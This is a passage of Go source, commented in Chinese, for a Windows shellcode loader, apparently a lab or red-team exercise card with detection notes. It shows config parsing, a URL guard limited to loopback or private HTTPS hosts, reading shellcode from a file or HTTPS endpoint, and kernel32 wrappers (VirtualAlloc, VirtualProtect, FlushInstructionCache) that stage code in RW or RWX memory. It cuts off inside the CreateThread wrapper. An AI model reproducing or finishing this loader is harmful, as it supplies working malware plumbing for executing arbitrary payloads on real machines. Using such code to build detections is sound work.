func (l *logger) warn(event, msg, errText string) { l.emit("WARN", event, 0, msg, errText, "", nil, nil) }
// fail：输出 ERROR 事件，携带主退出码 rc、短码化 errText 与可选 remoteAddr。
func (l *logger) fail(event string, rc int, msg, errText, remoteAddr string) {
	l.emit("ERROR", event, rc, msg, errText, remoteAddr, nil, nil) // 失败事件不带 bytes/duration_ms，避免误导
}
// close：关闭可选 <LOG_FILE> 并清空句柄指针，防止重复关闭；忽略关闭错误。
func (l *logger) close() { if l.file != nil { _ = l.file.Close(); l.file = nil } }

// newLogger：按 <LOG_LEVEL> 构造 logger，并在 path 非空时以追加模式打开 <LOG_FILE>。
// 输入 level 与 path，返回 logger 指针与 error；path=="" 只写 stderr 且不返回错误；
// 打开失败返回 nil 与原始 os 错误，由 run 归 E_PERM(4) 并写 log.open 失败日志。
func newLogger(level, path string) (*logger, error) {
	lg := &logger{level: levelRank(level)} // 先按级别建立只写 stderr 的 logger
	if path == "" { return lg, nil } // 未配置日志文件则无需触碰文件系统
	// Windows 上 0600 不改变已继承的目录 ACL；靶场需用 icacls 核对权限。
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600) // 不存在则建，已存在则按 UTF-8 无 BOM 追加
	if err != nil { return nil, err } // 打不开（权限被拒等）交由调用方归类为 E_PERM
	lg.file = f // 登记文件句柄供 emit 追加写与 defer close 使用
	return lg, nil
}
```
条件：见卡头前提；本段另需 `stderr` 可写，启用 `<LOG_FILE>` 时目标路径父目录可创建/追加且已用 `icacls` 核对仅当前用户可读写。
检测/噪声：日志为本程序自产记录，不是系统遥测；`<LOG_FILE>` 的创建与写入由本进程触发，内容只含事件名、路径、字节数、摘要前缀与错误码，不写载荷内容与凭据。

### 3. JSON 配置解析与字段白名单

本段定义 `configLoadResult` 与 `isKnownConfigKey`，并实现 `parseConfigJSON`：以 `encoding/json` 的 Token 流严格检查 UTF-8 无 BOM、顶层对象、重复键、已知字段必须为字符串以及对象后无尾随数据。输入为已读入的 `<CONFIG_FILE>` 字节，输出为已知字段表、未知字段数与错误；BOM/语法/重复键归 `E_JSON`(3)，已知字段类型不符归 `E_VERIFY`(3)，未知字段仅计数不打印名称与值。

```go
// GoShellcode加载器.go 第 3/10 段：JSON 配置解析与字段白名单
// configLoadResult 聚合 <CONFIG_FILE> 入口的解析结果：fields 为已知字符串字段表，
// path 为实际使用的配置路径，unknown 为忽略的未知字段数，rc/errText 承载失败时的退出码与短码。
type configLoadResult struct {
	fields map[string]string
	path string
	unknown, rc int
	errText string
}

// isKnownConfigKey：判断 JSON 键是否为本卡识别的六个字段。
// 输入 k，返回 true 表示该键需按字符串类型解析；其余字段仅做语法校验后忽略并计数。
func isKnownConfigKey(k string) bool {
	switch k { case "log_level", "log_file", "shellcode_file", "shellcode_url", "source", "mode": return true }
	return false // 未知字段不进入字段表，只累计数量
}

// parseConfigJSON：用 Token 流严格解析配置对象（RFC 8259 子集）。
// 输入 data 为文件原始字节，返回已知字符串字段 map、未知字段数与 error；
// 成功时 err 为 nil；BOM、非法 UTF-8、顶层非对象、键类型错、重复键、值语法错或尾随数据
// 归 E_JSON(3)，已知字段值不是字符串归 E_VERIFY(3)。encoding/json 默认允许后者覆盖前者，
// 这里用 seen 显式拒绝重复键以符合 D02 第 3.2 节。
func parseConfigJSON(data []byte) (map[string]string, int, error) {
	if bytes.HasPrefix(data, []byte{0xEF, 0xBB, 0xBF}) { return nil, 0, errors.New("E_JSON: UTF-8 BOM not allowed") } // 拒绝 UTF-8 BOM 开头
	if !utf8.Valid(data) { return nil, 0, errors.New("E_JSON: invalid UTF-8") } // 全量校验 UTF-8，避免静默替换非法字节
	dec := json.NewDecoder(bytes.NewReader(data)) // 基于内存字节构造流式解码器
	tok, err := dec.Token() // 读取第一个词法单元，期望为 '{'
	if err != nil { return nil, 0, errors.New("E_JSON: " + err.Error()) } // 空文件或语法错误到此返回
	if d, ok := tok.(json.Delim); !ok || d != '{' { return nil, 0, errors.New("E_JSON: top-level value must be an object") } // 顶层必须是对象
	out, seen, unknown := make(map[string]string), make(map[string]bool), 0 // 字段表、重复键集合、未知字段计数
	for dec.More() { // 逐个读取顶层对象的键值对
		keyTok, err := dec.Token() // 读取键名
		if err != nil { return nil, 0, errors.New("E_JSON: " + err.Error()) } // 键读取失败即语法错误
		key, ok := keyTok.(string) // 对象键必须是字符串
		if !ok { return nil, 0, errors.New("E_JSON: object key must be a string") } // 非字符串键拒绝
		if seen[key] { return nil, 0, errors.New("E_JSON: duplicate key") } // 重复键不按后者覆盖，直接拒绝
		seen[key] = true // 登记已出现键名
		var raw json.RawMessage // 先以原始消息接收值，保留类型信息
		if err := dec.Decode(&raw); err != nil { return nil, 0, errors.New("E_JSON: " + err.Error()) } // 值语法错误归 E_JSON
		if isKnownConfigKey(key) { // 白名单字段必须是字符串，否则类型不符
			var s string
			if err := json.Unmarshal(raw, &s); err != nil { // 类型不符归 E_VERIFY
				return nil, 0, errors.New("E_VERIFY: field " + key + " must be a string")
			}
			out[key] = s // 写入解码后的字符串字段
		} else { unknown++ } // 未知字段忽略，只累计数量，不打印字段名与值
	}
	if _, err := dec.Token(); err != nil { return nil, 0, errors.New("E_JSON: " + err.Error()) } // 消费 '}'
	if _, err := dec.Token(); err != io.EOF { return nil, 0, errors.New("E_JSON: trailing data after object") } // 对象后只允许结束，拒绝尾随内容
	return out, unknown, nil // 返回字段表与未知字段数
}
```
条件：见卡头前提；本段另需调用方已把配置文件限制在 1 MiB 内，纯内存解析不做二次文件读取。
检测/噪声：无独立行为，随主流程（配置合并与命令行解析、`--selftest`）触发；不产生文件、进程或网络事件，未知字段计数只以 WARN 事件输出数量。

### 4. 配置入口、四层取值与路径/靶场 URL 校验

本段实现 `loadConfigFile` 解析 `<CONFIG_FILE>` 入口（`--config > CSKF_CONFIG > ./cskf.json`），`pick` 完成单个字段的四层优先级取值，`validatePath` 限制 260 字符与相对路径 `..` 越界，`validateLabURL` 限定 `<SHELLCODE_URL>` 为 `https`、回环/私网 IP 或 `localhost`/`.test` 且无 userinfo/query/fragment。显式配置文件不存在返回 `E_NOT_FOUND`(1)，默认路径不存在则跳过文件层；路径或 URL 违例返回 `E_ARG`(1)。

```go
// GoShellcode加载器.go 第 4/10 段：配置入口、四层取值与路径/靶场 URL 校验
// loadConfigFile：解析 <CONFIG_FILE> 入口并读入 JSON 字段。输入 cliPath（--config 值，空串表示未指定），
// 返回 configLoadResult：成功时 fields/path/unknown 有效且 rc=0；显式路径不存在 rc=1(E_NOT_FOUND)，
// 默认路径不存在返回空字段表继续；路径越界/超 1 MiB 为 1(E_ARG)，读权限被拒 4(E_PERM)，
// 其他读错 2(E_INTERNAL)，JSON 解析或字段类型错误 3(E_JSON/E_VERIFY)。
func loadConfigFile(cliPath string) configLoadResult {
	path, explicit := cliPath, cliPath != "" // 显式标记决定是否允许文件缺失
	if !explicit { if v := os.Getenv("CSKF_CONFIG"); v != "" { path, explicit = v, true } } // 环境变量非空时作为显式配置路径
	if path == "" { path = defaultConfigPath } // 两层都未提供则回落到默认 ./cskf.json
	if err := validatePath(path); err != nil { return configLoadResult{rc: 1, errText: err.Error()} } // 先做路径长度与越界校验
	data, err := os.ReadFile(path) // 一次读入配置字节
	if err != nil {
		if os.IsNotExist(err) {
			if explicit { return configLoadResult{rc: 1, errText: "E_NOT_FOUND: explicit config file does not exist"} } // 显式指定不存在即失败
			return configLoadResult{path: path, fields: map[string]string{}} // 默认路径不存在：跳过文件层
		}
		if os.IsPermission(err) { return configLoadResult{rc: 4, errText: "E_PERM: config file read denied"} } // 读权限被拒归 E_PERM
		return configLoadResult{rc: 2, errText: "E_INTERNAL: read config failed"} // 其余文件读失败归 E_INTERNAL
	}
	if len(data) > maxConfigBytes { return configLoadResult{rc: 1, errText: "E_ARG: config file exceeds 1 MiB"} } // 限制配置 ≤1 MiB 后再解析
	fields, unknown, err := parseConfigJSON(data) // 严格解析 BOM/UTF-8/顶层对象/重复键/字段类型
	if err != nil { return configLoadResult{rc: 3, errText: err.Error()} } // 解析失败统一归退出码 3
	return configLoadResult{fields: fields, path: path, unknown: unknown} // 返回字段表、实际路径与未知字段计数
}

// pick：实现单个字段的四层优先级「命令行 > 环境变量 > JSON 字段 > 编译期默认值」。
// 输入 cli 值、envKey、jsonKey、def 与 fields；返回首个非空取值，空串一律视为未设置，
// 无失败分支；字段枚举与路径合法性由调用方 validateConfig 统一校验。
func pick(cli, envKey, jsonKey, def string, fields map[string]string) string {
	if cli != "" { return cli } // 命令行优先级最高
	if v := os.Getenv(envKey); v != "" { return v } // 环境变量非空覆盖 JSON 与默认值
	if v := fields[jsonKey]; v != "" { return v } // JSON 字段非空覆盖编译期默认值
	return def // 三层均未提供时用编译期默认宏
}

// validatePath：校验路径长度 ≤260 字符且相对路径不得用 ".." 越出工作目录。
// 输入 p，返回 error；超长或越界为 E_ARG(1)，绝对路径原样放行（由操作者限定靶场目录）。
func validatePath(p string) error {
	if len([]rune(p)) > 260 { return errors.New("E_ARG: path length exceeds 260 characters") } // 按 Unicode 字符数限制 260
	if filepath.IsAbs(p) { return nil } // 绝对路径直接允许，不做工作目录相对判断
	clean := filepath.Clean(p) // 规范化 "." 与 ".." 后再检查是否逃逸
	if clean == ".." || strings.HasPrefix(clean, ".."+string(filepath.Separator)) {
		return errors.New("E_ARG: relative path escapes working directory") // 规范化后仍以 .. 开头即越界
	}
	return nil // 相对路径位于工作目录内
}

// validateLabURL：把 <SHELLCODE_URL> 限定为本机/隔离靶场 HTTPS 端点。
// 输入 raw，返回解析后的 *url.URL 与 error；语法非法、非 https、含 userinfo/query/fragment、
// 空主机或主机非回环/私网 IP/localhost/.test 均归 E_ARG(1)，防止把真实地址或令牌写进 URL。
func validateLabURL(raw string) (*url.URL, error) {
	u, err := url.Parse(raw) // 先做 URL 语法解析
	if err != nil { return nil, errors.New("E_ARG: invalid URL syntax") } // 语法错误归 E_ARG
	if u.Scheme != "https" { return nil, errors.New("E_ARG: <SHELLCODE_URL> must use https") } // 强制 TLS，不允许 http
	if u.User != nil || u.RawQuery != "" || u.Fragment != "" {
		return nil, errors.New("E_ARG: URL must not contain userinfo, query or fragment") // 禁止凭据与查询参数外泄
	}
	host := u.Hostname() // 取不含端口的主机名
	if host == "" { return nil, errors.New("E_ARG: URL host is empty") } // 空主机拒绝
	if ip := net.ParseIP(host); ip != nil { // IP 字面量分支
		if ip.IsLoopback() || ip.IsPrivate() { return u, nil } // 仅允许回环与 RFC 1918 私网地址
		return nil, errors.New("E_ARG: URL host must be loopback or private lab address") // 公网 IP 拒绝
	}
	lower := strings.ToLower(host) // 域名分支：大小写无关比较
	if lower == "localhost" || strings.HasSuffix(lower, ".test") { return u, nil } // 仅允许本机名与保留测试域
	return nil, errors.New("E_ARG: URL host must be loopback, private or .test lab endpoint") // 其他域名拒绝（含 DNS 重绑定风险）
}
```
条件：见卡头前提；本段另需 `<CONFIG_FILE>` 与 `<SHELLCODE_FILE>` 路径满足 ≤260 字符且不越出工作目录（相对路径），`--source http` 时 `<SHELLCODE_URL>` 须为回环/私网/`localhost`/`.test` 的 HTTPS 端点。
检测/噪声：读取 `<CONFIG_FILE>` 属本地文件访问，可被文件审计遥测记录；`os.Getenv` 与 URL 字符串校验为纯本机内存操作，不产生进程或网络事件。

### 5. 配置合法性校验与命令行合并

本段实现 `validateConfig` 与 `parseConfig`：前者把日志级别归一为大写并检查 `source`/`mode` 枚举、路径约束以及 `--source http` 下 `<SHELLCODE_URL>` 的必要性；后者用 `flag.FlagSet` 解析七个选项与两个开关，调用 `loadConfigFile`、`pick`、`validateConfig` 完成四层合并。解析失败返回 `nil`、退出码 1 与 `E_ARG` 文本；`--help` 提前返回零值配置以打印用法；配置文件错误则原样透传 1/2/3/4。

```go
// GoShellcode加载器.go 第 5/10 段：配置合法性校验与命令行合并
// validateConfig：对合并后的 config 做取值校验并就地规范化 logLevel。
// 输入/输出 c，返回 error；非法 --log-level/--source/--mode、路径越界或 --source http
// 缺少/不合规 <SHELLCODE_URL> 均归 E_ARG(1)，由 parseConfig 转为退出码 1。
func validateConfig(c *config) error {
	c.logLevel = strings.ToUpper(c.logLevel) // 级别大小写无关，统一转大写便于比较与日志输出
	switch c.logLevel { case "DEBUG", "INFO", "WARN", "ERROR": default: return errors.New("E_ARG: invalid --log-level") } // 仅接受四个 D02 级别
	switch c.source { case "file", "http": default: return errors.New("E_ARG: --source must be file or http") } // 输入来源枚举
	switch c.mode { case "rw-rx", "rwx": default: return errors.New("E_ARG: --mode must be rw-rx or rwx") } // 内存权限模式枚举
	for _, p := range []string{c.configPath, c.shellcodeFile} { if err := validatePath(p); err != nil { return err } } // 配置与测试桩路径均须合法
	if c.logFile != "" { if err := validatePath(c.logFile); err != nil { return err } } // 可选日志文件路径同样受 260 字符与越界约束
	if c.source == "http" { // 仅 HTTP 来源需要并检查 URL
		if c.shellcodeURL == "" { return errors.New("E_ARG: <SHELLCODE_URL> required when --source http") } // 缺少 URL 直接拒绝
		if _, err := validateLabURL(c.shellcodeURL); err != nil { return err } // 复用靶场 URL 护栏
	}
	return nil // 全部字段通过
}

// parseConfig：解析命令行并按四层优先级生成最终配置，是 run 的第一步。
// 输入 args（不含程序名），返回 *config、退出码与错误文本；成功时 rc=0 且 errText 为空；
// 命令行语法/位置参数/校验失败返回 nil, 1, "E_ARG: ..."；配置文件错误透传 loadConfigFile 的 rc；
// help 时返回仅置位 help 的空 config，不读取配置文件也不校验路径。
func parseConfig(args []string) (*config, int, string) {
	c := &config{} // 空配置，各字段随后由 pick 填充
	fs := flag.NewFlagSet("go-shellcode-loader", flag.ContinueOnError) // 独立 FlagSet，避免污染全局默认命令行
	fs.SetOutput(io.Discard) // 命令行错误统一转成 JSON Lines，不污染 stderr
	var cliConfig, cliLevel, cliLogFile, cliFile, cliURL, cliSource, cliMode string // 暂存命令行显式值，空串表示未提供
	var selftest, help bool
	fs.StringVar(&cliConfig, "config", "", "<CONFIG_FILE> path") // 配置文件入口（最高优先级）
	fs.StringVar(&cliLevel, "log-level", "", "<LOG_LEVEL>") // 日志级别
	fs.StringVar(&cliLogFile, "log-file", "", "<LOG_FILE>") // 可选日志文件
	fs.StringVar(&cliFile, "shellcode-file", "", "<SHELLCODE_FILE> path") // 本地测试桩路径
	fs.StringVar(&cliURL, "shellcode-url", "", "<SHELLCODE_URL> (https lab endpoint)") // 回环靶场 HTTPS 端点
	fs.StringVar(&cliSource, "source", "", "input source: file or http") // 输入来源开关
	fs.StringVar(&cliMode, "mode", "", "memory mode: rw-rx or rwx") // 内存权限模式开关
	fs.BoolVar(&selftest, "selftest", false, "read-only input validation; no execution") // 只读自检开关
	fs.BoolVar(&help, "help", false, "print usage") // 帮助开关
	if err := fs.Parse(args); err != nil { return nil, 1, "E_ARG: " + oneLine(err.Error(), 200) } // 未知选项或缺值归 E_ARG
	if fs.NArg() != 0 { return nil, 1, "E_ARG: unexpected positional argument" } // 拒绝多余位置参数
	if help { c.help = true; return c, 0, "" } // 帮助路径不继续合并与校验
	res := loadConfigFile(cliConfig) // 解析 <CONFIG_FILE> 入口并读取 JSON 字段
	if res.rc != 0 { return nil, res.rc, res.errText } // 配置文件错误按原退出码透传
	c.configPath, c.unknownFields = res.path, res.unknown // 记录实际配置路径与未知字段数量
	c.logLevel = pick(cliLevel, "CSKF_LOG_LEVEL", "log_level", defaultLogLevel, res.fields) // 合并日志级别
	c.logFile = pick(cliLogFile, "CSKF_LOG_FILE", "log_file", defaultLogFile, res.fields) // 合并日志文件
	c.shellcodeFile = pick(cliFile, "CSKF_SHELLCODE_FILE", "shellcode_file", defaultShellcodeFile, res.fields) // 合并测试桩路径
	c.shellcodeURL = pick(cliURL, "CSKF_SHELLCODE_URL", "shellcode_url", defaultShellcodeURL, res.fields) // 合并靶场 URL
	c.source = pick(cliSource, "CSKF_SOURCE", "source", defaultSource, res.fields) // 合并输入来源
	c.mode = pick(cliMode, "CSKF_MODE", "mode", defaultMode, res.fields) // 合并内存模式
	c.selftest = selftest // 写入只读自检标记
	if err := validateConfig(c); err != nil { return nil, 1, err.Error() } // 统一校验枚举、路径与 URL
	return c, 0, "" // 配置就绪
}
```
条件：见卡头前提；本段另需命令行参数或 `CSKF_*` 环境变量按 D02 四层优先级提供，显式 `--config` 路径必须可读且为 UTF-8 无 BOM 对象。
检测/噪声：`config.parse` 与 `config.merged`/`config.unknown_fields` 为本程序日志，不写配置原文；Sysmon 1/4688 的 `CommandLine` 会记录本进程启动参数，不含载荷内容。

### 6. 本地测试桩文件与回环 HTTPS 输入读取

本段定义 `ioResult` 并给出两个输入入口：`readShellcodeFile` 经 `os.Stat`/`os.ReadFile` 读取自备无害测试桩并校验 1 B–16 MiB；`fetchShellcode` 复用 `validateLabURL` 护栏，以强制 TLS 1.2+、系统根证书、无代理、禁重定向的 `http.Client` 读取回环 HTTPS 端点，并检查 Content-Length 与 `io.LimitReader(..., maxShellcodeBytes+1)` 双重上限。不存在归 `E_NOT_FOUND`(1)，目录/空输入/超长/URL 越界归 `E_ARG`(1)，权限被拒归 `E_PERM`(4)，TLS 证书失败或非 200 归 `E_VERIFY`(3)，超时与网络错误归 `E_TIMEOUT`/`E_NET`(2)；日志 `remote_addr` 只记 `IP:端口`。

```go
// GoShellcode加载器.go 第 6/10 段：本地测试桩文件与回环 HTTPS 输入读取
// ioResult 统一封装输入读取结果：data 为测试桩字节，rc/errText 承载失败码与短码，
// remoteAddr 只在 HTTP 分支填写 IP:端口，供日志脱敏输出（不写完整 URL）。
type ioResult struct { data []byte; rc int; errText, remoteAddr string }

// readShellcodeFile：读取 <SHELLCODE_FILE> 并校验存在性、类型与 1 B–16 MiB 长度。
// 输入 path，返回 ioResult；不存在为 1(E_NOT_FOUND)，目录/空文件/超过 16 MiB 为 1(E_ARG)，
// 权限被拒为 4(E_PERM)，其余 stat 或读失败为 2(E_INTERNAL)；成功时 rc=0 且 data 有效。
func readShellcodeFile(path string) ioResult {
	info, err := os.Stat(path) // 先取元信息以区分目录、不存在与权限错误
	if err != nil {
		if os.IsNotExist(err) { return ioResult{rc: 1, errText: "E_NOT_FOUND: shellcode file does not exist"} } // 文件缺失归 E_NOT_FOUND
		if os.IsPermission(err) { return ioResult{rc: 4, errText: "E_PERM: shellcode file access denied"} } // 访问被拒归 E_PERM
		return ioResult{rc: 2, errText: "E_INTERNAL: stat shellcode file failed"} // 其他 stat 错误归 E_INTERNAL
	}
	if info.IsDir() { return ioResult{rc: 1, errText: "E_ARG: shellcode path is a directory"} } // 拒绝把目录当测试桩读取
	data, err := os.ReadFile(path) // 已知 ≤16 MiB 上限由后续校验兜底，一次读入简化生命周期
	if err != nil {
		if os.IsPermission(err) { return ioResult{rc: 4, errText: "E_PERM: shellcode file read denied"} } // 读权限被拒归 E_PERM
		if os.IsNotExist(err) { return ioResult{rc: 1, errText: "E_NOT_FOUND: shellcode file does not exist"} } // stat 后被删除归 E_NOT_FOUND
		return ioResult{rc: 2, errText: "E_INTERNAL: read shellcode file failed"} // 其余读失败归 E_INTERNAL
	}
	if len(data) == 0 { return ioResult{rc: 1, errText: "E_ARG: empty shellcode file"} } // 空输入不可作为线程入口
	if len(data) > maxShellcodeBytes { return ioResult{rc: 1, errText: "E_ARG: shellcode file exceeds 16 MiB"} } // 复验长度上限，防止超大文件进入内存
	return ioResult{data: data} // 成功返回测试桩字节，rc 默认为 0
}

// fetchShellcode：从本机/隔离测试端点读取自备测试桩，强制 TLS、禁重定向并双层限制 16 MiB。
// 输入 rawURL（<SHELLCODE_URL>），返回 ioResult；URL 越界/空响应/超长为 1(E_ARG)，
// 证书校验失败或非 200 为 3(E_VERIFY)，超时为 2(E_TIMEOUT)，其余连接与读失败为 2(E_NET)；
// 成功时 data 有效且 remoteAddr 仅含主机与端口。
func fetchShellcode(rawURL string) ioResult {
	u, err := validateLabURL(rawURL) // 复用 https + 回环/私网/.test + 无 userinfo/query/fragment 护栏
	if err != nil { return ioResult{rc: 1, errText: err.Error()} } // URL 约束违例归 E_ARG
	client := &http.Client{ // 构造受限客户端，不提供关闭 TLS 校验的开关
		Timeout: 10 * time.Second, // 整体请求超时，避免挂住加载器
		Transport: &http.Transport{
			// 保持系统根证书校验（InsecureSkipVerify 默认 false），不提供关闭开关。
			TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}, // TLS 1.2+ 且使用系统信任根
			Proxy: nil, // 不使用环境代理，避免靶场流量外泄
			DialContext: (&net.Dialer{Timeout: 5 * time.Second}).DialContext, // 限制建连超时 5 秒
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }, // 禁 3xx 外跳，直接把 3xx 视为非 200
	}
	req, err := http.NewRequest(http.MethodGet, u.String(), nil) // 构造 GET 请求，无自定义头与凭据
	if err != nil { return ioResult{rc: 1, errText: "E_ARG: invalid HTTP request"} } // 请求构造失败归 E_ARG
	resp, err := client.Do(req) // 发起 HTTPS 请求并等待响应头
	remote := u.Host // 已拒绝 userinfo，因此只含主机与端口
	if err != nil { // 按证书校验、超时、网络错误分类，避免把 TLS 失败误当网络错误
		var verifyErr *tls.CertificateVerificationError
		var hostErr x509.HostnameError
		var authErr x509.UnknownAuthorityError
		var netErr net.Error
		if errors.As(err, &verifyErr) || errors.As(err, &hostErr) || errors.As(err, &authErr) {
			return ioResult{rc: 3, errText: "E_VERIFY: TLS certificate verification failed", remoteAddr: remote} // 自签证书未被信任或主机名不匹配归 E_VERIFY
		}
		if errors.As(err, &netErr) && netErr.Timeout() {
			return ioResult{rc: 2, errText: "E_TIMEOUT: HTTPS request timed out", remoteAddr: remote} // 建连或请求超时归 E_TIMEOUT
		}
		return ioResult{rc: 2, errText: "E_NET: " + oneLine(err.Error(), 200), remoteAddr: remote} // 连接被拒/DNS/重置归 E_NET，错误文本单行截断
	}
	defer resp.Body.Close() // 无论成功与否都关闭响应体，避免连接泄漏
	if resp.StatusCode != http.StatusOK {
		return ioResult{rc: 3, errText: fmt.Sprintf("E_VERIFY: HTTP status %d", resp.StatusCode), remoteAddr: remote} // 非 200（含被拦截的 3xx）归 E_VERIFY
	}
	if resp.ContentLength > maxShellcodeBytes {
		return ioResult{rc: 1, errText: "E_ARG: declared Content-Length exceeds 16 MiB", remoteAddr: remote} // 先看声明长度，提前拒绝超大响应
	}
	// LimitReader 多读 1 字节，覆盖 Content-Length 缺失或与实际长度不符的情况。
	data, err := io.ReadAll(io.LimitReader(resp.Body, maxShellcodeBytes+1)) // 流式读取至 16 MiB+1 即止，防止无界缓冲
	if err != nil {
		var netErr net.Error
		if errors.As(err, &netErr) && netErr.Timeout() {
			return ioResult{rc: 2, errText: "E_TIMEOUT: HTTPS body read timed out", remoteAddr: remote} // 响应体读取超时归 E_TIMEOUT
		}
		return ioResult{rc: 2, errText: "E_NET: HTTPS body read failed", remoteAddr: remote} // 读中断或重置归 E_NET
	}
	if len(data) == 0 { return ioResult{rc: 1, errText: "E_ARG: empty HTTP body", remoteAddr: remote} } // 空响应体归 E_ARG
	if len(data) > maxShellcodeBytes { return ioResult{rc: 1, errText: "E_ARG: HTTP body exceeds 16 MiB", remoteAddr: remote} } // 实读长度复验，超出 16 MiB 归 E_ARG
	return ioResult{data: data, remoteAddr: remote} // 成功返回响应体与脱敏地址
}
```
条件：见卡头前提；本段另需 `<SHELLCODE_FILE>` 为操作者自备无害测试桩（如 `31 C0 C3`），非空且 ≤16 MiB 并通过 `validatePath`；仅 `--source http` 时另需回环/私网 HTTPS 端点启用 TLS 1.2+ 且证书由实验主机信任，不经过代理、不重定向、响应体为 1 B–16 MiB。
检测/噪声：读取本地测试桩可被文件审计或 EDR 文件读取遥测记录，失败分支写 `bytes.read`/`selftest.input` 的 ERROR 日志且不打印字节内容；仅 HTTP 分支产生 Sysmon 3 `NetworkConnect`（`DestinationIp`/`DestinationPort`）与本地 TLS 握手，`remote_addr` 只含 `IP:端口`，不写 URL 与响应体。

### 7. kernel32.dll 延迟解析与前三个 Win32 包装

本段定义 `win32API` 结构保存八个 `kernel32.dll` 延迟解析导出，`loadWin32API` 仅在非 `--selftest` 路径调用 `NewLazyDLL`/`NewProc` 并逐个 `Find()`，任一缺失归 `E_NOT_FOUND`(1)；随后给出 `alloc`/`protect`/`flush` 三个包装，统一「`r1 == 0` 判失败 → 立刻 `syscall.GetLastError()`」语义，避免被 `LazyProc.Call` 可能携带的陈旧 LastError 误导。

```go
// GoShellcode加载器.go 第 7/10 段：kernel32.dll 延迟解析与前三个 Win32 包装
// win32API 保存 kernel32.dll 的延迟解析导出；CreateThread 按清单行走 syscall.Syscall6(Addr(), 6, ...)。
// 八个指针分别对应分配、改保护、刷新指令缓存、建线程、等待、读退出码、释放与关句柄。
type win32API struct {
	virtualAlloc, virtualProtect, flushInstructionCache, createThread *syscall.LazyProc
	waitForSingleObject, getExitCodeThread, virtualFree, closeHandle *syscall.LazyProc
}

// loadWin32API：只在执行路径调用；--selftest 不进入此处，不触发 LoadLibraryExW/GetProcAddress。
// 输入无，返回 *win32API 与 error；任一导出 Find() 失败即返回 nil 与原始错误，
// 由 run 归 E_NOT_FOUND(1) 并写 api.resolve 失败日志，此时尚未分配执行页或创建线程。
func loadWin32API() (*win32API, error) {
	dll := syscall.NewLazyDLL("kernel32.dll") // 延迟加载：首次 Find/Call 才解析 DLL
	api := &win32API{ // 逐个声明本链路所需导出，不在导入表直接硬依赖
		virtualAlloc: dll.NewProc("VirtualAlloc"), // 提交私有页（RW 或 RWX）
		virtualProtect: dll.NewProc("VirtualProtect"), // rw-rx 模式下把页由 RW 翻为 RX
		flushInstructionCache: dll.NewProc("FlushInstructionCache"), // 写入代码后刷新指令缓存
		createThread: dll.NewProc("CreateThread"), // 在本进程创建线程；经 Syscall6 调用
		waitForSingleObject: dll.NewProc("WaitForSingleObject"), // 阻塞等待线程退出
		getExitCodeThread: dll.NewProc("GetExitCodeThread"), // 读取线程 32 位退出码用于日志
		virtualFree: dll.NewProc("VirtualFree"), // MEM_RELEASE 释放私有页
		closeHandle: dll.NewProc("CloseHandle"), // 关闭线程句柄
	}
	for _, p := range []*syscall.LazyProc{
		api.virtualAlloc, api.virtualProtect, api.flushInstructionCache, api.createThread, // 分配/保护/缓存/建线程四组导出
		api.waitForSingleObject, api.getExitCodeThread, api.virtualFree, api.closeHandle, // 等待/退出码/释放/关句柄四组导出
	} {
		if err := p.Find(); err != nil { return nil, err } // 显式解析，缺失即提前失败
	}
	return api, nil // 八个导出全部可用
}

// 以下包装统一「r1 == 0 判失败 → 立刻 GetLastError」语义：
// LazyProc.Call 的 lastErr 在 Windows 上可能带陈旧 LastError，不能单独作为失败判据。
// alloc：以指定保护标志在当前进程提交私有页。输入 size 与 protect，
// 返回分配基址 r1 与 syscall.Errno；r1==0 时立刻取 GetLastError()，否则 errno 为 0。
func (a *win32API) alloc(size, protect uintptr) (uintptr, syscall.Errno) {
	r1, _, _ := a.virtualAlloc.Call(0, size, memCommit|memReserve, protect) // lpAddress=NULL 让系统选基址；MEM_COMMIT|MEM_RESERVE 一次提交
	if r1 == 0 { return 0, syscall.GetLastError() } // 失败立刻取 last-error，防后续日志覆盖
	return r1, 0 // 返回私有页起始地址
}
// protect：修改目标页保护并回传旧保护值。输入 addr、size 与 newProtect，
// 返回 (oldProtect, 0) 或 (0, GetLastError())；lpflOldProtect 必须是可写 DWORD 地址。
func (a *win32API) protect(addr, size, newProtect uintptr) (uintptr, syscall.Errno) {
	var oldProtect uintptr // lpflOldProtect 必须指向可写 DWORD，不能为 NULL
	r1, _, _ := a.virtualProtect.Call(addr, size, newProtect, uintptr(unsafe.Pointer(&oldProtect))) // 按页粒度改保护，旧值写入局部栈变量
	if r1 == 0 { return 0, syscall.GetLastError() } // 失败立刻取 last-error
	return oldProtect, 0 // 成功返回旧保护标志，供调用方核对或忽略
}
// flush：刷新当前进程指定区间的指令缓存。输入 addr 与 size，
// 返回 0 表示成功，失败返回立刻读取的 GetLastError()；hProcess 用伪句柄无需关闭。
func (a *win32API) flush(addr, size uintptr) syscall.Errno {
	r1, _, _ := a.flushInstructionCache.Call(currentProcess, addr, size) // hProcess 为伪句柄，无需关闭
	if r1 == 0 { return syscall.GetLastError() } // 失败立刻取 last-error
	return 0 // 写入代码后的 Win32 契约步骤完成
}
```
条件：见卡头前提；本段另需目标 Windows 的 `kernel32.dll` 导出 `VirtualAlloc`/`VirtualProtect`/`FlushInstructionCache` 等八个函数，仅在非 `--selftest` 路径解析。
检测/噪声：`NewLazyDLL`/`Find` 会触发 `LoadLibraryExW`/`GetProcAddress`，解析失败写 `api.resolve` ERROR 日志；`VirtualAlloc` 私有提交页与后续页保护变化构成 RW→RX 或 RWX 内存特征。

### 8. 线程生命周期包装、错误映射、清零与只读自检

本段补齐 `createThread`/`wait`/`exitCode`/`free`/`close` 五个 Win32 包装，其中 `createThread` 按清单行要求经 `syscall.Syscall6(Addr(), 6, ...)` 传入 x64 六个参数；`win32ExitCode` 把 Win32 错误码 5/6、87 与其他值映射到 D02 退出码 4/1/2；`zeroBytes` 与 `zeroUintptrMem` 分别清零 Go 堆输入与系统分配页；`runSelftest` 只读读取输入并输出长度与 SHA-256 前 8 位，不调用任何 Win32 内存或线程 API。

```go
// GoShellcode加载器.go 第 8/10 段：线程生命周期包装、错误映射、清零与只读自检
// createThread：在本进程内以可执行页地址为入口创建线程。输入 startAddr，
// 返回线程句柄与 syscall.Errno；句柄为 0 时立刻取 GetLastError()，否则 errno 为 0。
func (a *win32API) createThread(startAddr uintptr) (uintptr, syscall.Errno) {
	// 清单行要求 syscall.Syscall 调用 CreateThread；x64 下共 6 个参数，
	// 故用同系列 syscall.Syscall6（syscall.Syscall 只接受 3 个参数）。
